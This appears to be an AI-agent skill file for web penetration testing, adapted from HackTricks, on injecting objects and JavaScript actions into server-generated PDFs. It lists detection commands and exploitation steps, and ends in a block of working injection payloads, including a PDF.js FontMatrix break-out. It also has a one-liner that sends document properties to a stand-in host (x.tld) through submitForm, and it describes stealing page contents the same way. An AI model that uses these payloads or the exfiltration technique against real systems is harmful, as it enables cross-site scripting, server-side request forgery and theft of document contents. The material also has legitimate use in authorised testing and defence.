---
name: pdf-injection
description: PDF generation and injection. Injecting objects, JavaScript actions, or annotations into server-generated PDFs to reach same-origin XSS (PDF.js), blind SSRF via remote resources, and local file read in the renderer. Triggers: user content rendered into PDFs (invoices, reports, tickets), html-to-pdf converters (wkhtmltopdf, headless Chrome), PDF.js viewers. Use when attacker input flows into a PDF the server builds or a viewer renders.
---

# pdf-injection — consolidated hunting skill

> **Consolidated skill (card-built).** Folded from the methodology/cards/vuln library; card sources are cited inline. The cards directory under the engagement tree is left intact.

# ═══ Technique cards (folded from methodology/cards/vuln) ═══

_1 technique card folded into this skill:_

- `pdf-injection.md`

## Cards

<!-- card:pdf-injection.md -->
### ▸ PDF Injection (object/action injection in generated PDFs)
*source: `methodology/cards/vuln/pdf-injection.md`*

# PDF Injection (object/action injection in generated PDFs)

`pentesting-web/xss-cross-site-scripting/pdf-injection.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/pentesting-web/xss-cross-site-scripting/pdf-injection.md)

> When user input is reflected unescaped inside a generated PDF string/dictionary, you can break out and graft action dictionaries or whole objects to run PDF JavaScript, perform SSRF/blind callbacks, steal document content, or pivot to origin XSS / Acrobat trusted-function RCE.

## Fire when you see (fingerprints)
- User-controlled value reflected inside a PDF ( ... ) string, /URI ( ... ), /JS ( ... ), or a field/annotation dictionary
- Server-side PDF generation / HTML-to-PDF pipeline, invoice/report/ticket PDF exports
- Library helper calls like addJS(...), createAnnotation(...), dictionary setters
- Viewer context: Acrobat/Reader (rich JS API), Chrome/Edge PDFium (limited), Firefox/PDF.js
- PDF.js embedded in web app (pdfjs-dist <= 4.1.392; Firefox <126 / ESR <115.11)


## Detection
- Download the generated PDF and inspect, do not guess
- qpdf --qdf --object-streams=disable victim.pdf readable.pdf to normalize structure
- pdfid.py readable.pdf ; pdf-parser.py -search '/JS' -search '/AA' -search '/OpenAction' readable.pdf
- rg -n '/URI|/JS|/AA|/OpenAction|/Subtype /Link|/Subtype /Widget' readable.pdf to locate reflected sink
- Inject a single unescaped ( ) or \ into the reflected field and observe whether PDF structure breaks
- Distinguish PDF-feature support (app.alert) from PDF object injection from viewer vuln from true origin-JS


## Exploitation
- Link/URI break-out: close original /URI string then inject /A << /S /JavaScript /JS (...) >> action
- OpenAction JS-on-open, /A JS-on-click, /AA additional-actions (/O open/focus, /E mouse-enter/hover)
- Widget/AcroForm upgrade: turn annotation into /Subtype /Widget with fake /Parent /FT /Btn to make JS run in restrictive browser viewers (PortSwigger technique)
- New-object injection by inserting raw line breaks: \nendobj\n10 0 obj\n<<...>>\nendobj
- Blind SSRF/POST via injected widget/text field + this.submitForm(...)
- Content theft: loop getPageNthWord across numPages, exfil via submitForm
- Blind enumeration: for(i in this){try{this.submitForm('https://x.tld?'+i+'='+this[i])}catch(e){}}
- CVE-2024-4367 PDF.js FontMatrix injection → arbitrary JS in PDF.js context (stored XSS on embedding origin)
- CVE-2026-25755 jsPDF addJS() fails to escape parens → object injection via library helper
- Adobe Acrobat trusted-function escalation via prototype pollution (object-key→eval, object-vs-string confusion, undeclared privileged identifier via inherited Object.prototype getter) → app.trustedFunction registration, file read + URL launch in privileged JS context


## Escalation
- PDF JS → origin XSS when viewer is embedded (PDF.js FontMatrix)
- PDF JS → blind SSRF / document exfiltration via submitForm
- Acrobat privileged-context execution (arbitrary file read, URL launching) — NOT native OS command exec / root
- Chain hover/click action → staged content-theft → OOB exfil


## Bypasses
- App validates only the visible URL but not raw PDF string escaping → replace link with JS action
- Widget-with-fake-parent trick bypasses browser-viewer restrictions that ignore naive /JS (app.alert)
- FontMatrix [1 2 3 4 5 (0\); alert\('pwned')] bypasses PDF.js numeric assumption; isEvalSupported=false blocks it


## Payloads
```
/OpenAction << /S /JavaScript /JS (app.alert(1)) >>
(https://victim.internal/) ) /A << /S /JavaScript /JS (app.alert("PDF pwned")) >> /Next (
#)>> << /Type /Annot /Rect [0 0 900 900] /Subtype /Widget /Parent << /FT /Btn /T(a) >> /A << /S /JavaScript /JS (app.alert(1)) >>
/AA << /E << /S /JavaScript /JS (app.alert(1)) >> >>
/FontMatrix [1 2 3 4 5 (0\); alert\('pwned')]
doc.addJS("console.log('x');) >> /AA << /O << /S /JavaScript /JS (app.alert('Hacked')) >> >>")
```


## Tools
- qpdf
- pdfid.py / pdf-parser.py (Didier Stevens)
- ripgrep (rg)
- PortSwigger portable-data-exfiltration sample corpus
- PayloadsAllThePDFs
- malicious-pdf generator


## Notes
- Seeing app.alert(1) only proves the viewer runs embedded PDF JS/actions — NOT arbitrary DOM JS in the surrounding web origin.
- Most wins still start from one unescaped (, ), or \ inside a PDF string.
- High-value sinks: link annotations (/Subtype /Link,/A,/URI), widget/AcroForm (/AA,/FT), catalog actions (/OpenAction,/Names,/JavaScript), metadata that becomes annotation names/popups, library emit helpers.
- Audit desktop JS runtimes for: for...in keys reaching eval/Function, string methods on un-normalized values, undeclared identifiers in trusted helpers, inherited-property reads vs own-property checks, generic callback/stream adapters reachable from privileged registration APIs.
- Defensive tells: escaping \()  before string insertion, hex strings <...> for untrusted data, stripping /OpenAction//AA//Launch//SubmitForm//JavaScript, patched PDF.js/jsPDF.


## Related
- HTML-to-PDF file reads (file-inclusion)
- ReportLab/xhtml2pdf triple-bracket RCE CVE-2023-33733
- Prototype Pollution (nodejs-proto)
- PDF file analysis (forensic methodology)

---

